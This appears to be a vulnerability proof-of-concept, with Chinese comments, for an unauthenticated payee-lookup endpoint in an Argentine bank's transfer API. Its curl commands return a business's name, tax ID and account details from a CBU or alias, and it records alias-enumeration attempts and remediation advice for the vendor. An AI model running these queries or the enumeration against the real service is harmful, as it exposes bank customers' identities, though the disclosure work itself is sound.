# OBE transferencias-inmediatas BFF /destinatarios 未授权按 CBU/alias 反查收款人身份
# 环境：ARTEX 执行机 2026-11-13，curl --noproxy '*' 直连，无代理无 Cookie 无 Authorization
# 说明：HOST 用占位符；下方 CBU/alias 为验证时使用的示例标识符，可换成任一新取得的真实键

HOST=<OBE_HOST>
BASE="https://$HOST/obe/modulos/transferencias-inmediatas/api/v1.0"

## 1) 阳性：CBU → 收款人身份
curl -sS --noproxy '*' -D - -H 'Accept: application/json' \
  "$BASE/destinatarios?identificador=0150917901000120259585"
# 200
# {"destinatario":"MSTORE INTEGRAL S.R.L.",
#  "numeroDocumento":"30718823583",
#  "cuentas":[{"cbu_cvu":"0150917901000120259585",
#              "alias":"VERDES.HOYO.PETALO",
#              "nombreTitular":null,
#              "nombreBanco":"ICBC",
#              "idMoneda":80,
#              "tipoCuenta":"CA"}],
#  "tipoPersona":"PJ"}

## 2) 别名方向：alias → CBU（大小写不敏感）
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "$BASE/destinatarios?identificador=VERDES.HOYO.PETALO"   # 200 同一对象

## 3) 阴性对照 1：不存在的键 → 422 business（证明实时查询）
curl -sS --noproxy '*' -H 'Accept: application/json' \
  "$BASE/destinatarios?identificador=0170099520000042422221"
# 422 {"codigo":"10002","detalle":"...BusinessException:  Error al obtener
#      información del destinatario con clave 0170099520000042422221"}

## 4) 阴性对照 2：同模块邻居端点确有鉴权（孤立缺口，不是网关放行）
for p in agenda conceptos cbuValido cuentasDebitoPermitidas \
         transferenciaInmediata dobleFactor/solicitar Usuario/informacion-usuario; do
  printf '== %s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w '[%{http_code}]\n' \
    -H 'Accept: application/json' "$BASE/$p"
done
# 实测全部 401 {"codigo":"00002","titulo":"No autenticado",
#   "detalle":"System.Security.Authentication.AuthenticationException:  Unauthorized"}

## 5) 佐证：匿名可读的 swagger（21 路径 security=None → 鉴权按端点实现）
curl -sS --noproxy '*' "$BASE/swagger.json" -o swagger_ti.json
wc -c swagger_ti.json      # 31936

## 盲枚举上限实测（结论：不可盲扫，必须预先掌握真实键）
#  - 6 个按 CBU 校验位算法构造的随机合法 CBU  → 全部 422 miss
#  - 约 400 个随机三段西语 alias             → 全部 422 miss
#  实现见同会话 alias_gen.py / dest_enum.py（不在库内）

## 判据
# 200 + destinatario/numeroDocumento/cuentas[]  → 未授权身份反查成立
# 不存在的键 422、邻居端点 401                  → 确为孤立漏配且为实时查询
# 上限：需已知真实 CBU/alias；全部写操作在 401 之后，无写入/执行面

## 修复建议（报给厂商口径）
# 1) 给 /destinatarios 加与同模块一致的认证过滤器
# 2) 若转账页必须校验收款人，改登录会话 + 限定当前企业范围 + 限频与审计
# 3) 移除匿名可读的 swagger.json